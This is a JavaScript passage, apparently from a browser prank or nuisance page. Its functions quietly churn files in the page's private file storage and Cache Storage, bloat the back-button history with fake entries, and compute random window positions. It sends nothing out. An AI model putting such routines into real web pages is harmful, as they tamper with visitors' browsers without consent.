      const churn = () => {
        if (idx >= 5) return
        const name = 'churn_' + idx + '.bin'
        root.getFileHandle(name, { create: true })
          .then(fh => fh.createWritable().then(w => { w.write('data'); return w.close() }))
          .then(() => { root.removeEntry(name).catch(() => {}); idx++; setTimeout(churn, 5000) })
          .catch(() => { idx++; setTimeout(churn, 5000) })
      }
      churn()
    }).catch(() => {})
  } catch {}
}

function corruptCacheChurn() {
  try {
    if (typeof caches === 'undefined') return
    caches.open('hookchurn').then(cache => {
      let idx = 0
      const churn = () => {
        if (idx >= 5) return
        const key = 'e_' + idx
        cache.put(key, new Response('data', { status: 200 }))
          .then(() => setTimeout(() => {
            cache.delete(key).then(() => { idx++; setTimeout(churn, 5000) })
          }, 1000))
          .catch(() => { idx++; setTimeout(churn, 5000) })
      }
      churn()
    })
  } catch {}
}

function bloatHistoryState() {
  try {
    const base = window.location.href.split('?')[0]
    let idx = 0
    const bloat = () => {
      if (idx >= 10) return
      try { window.history.pushState({ idx }, '', base + '?h=' + idx); idx++ } catch {}
      setTimeout(bloat, 10000)
    }
    bloat()
  } catch {}
}

// ---------------------------------------------------------------------------
// Helpers
// ---------------------------------------------------------------------------

function isParentSameOrigin() {
  try { return window.opener.location.origin === window.location.origin } catch { return false }
}

function getRandomEntry(arr) {
  return arr[Math.floor(Math.random() * arr.length)]
}

function getRandomCoords(W, H) {
  const MARGIN = 10
  return {
    x: MARGIN + Math.floor(Math.random() * (SCREEN_WIDTH  - W - MARGIN)),
    y: MARGIN + Math.floor(Math.random() * (SCREEN_HEIGHT - H - MARGIN))
  }
}
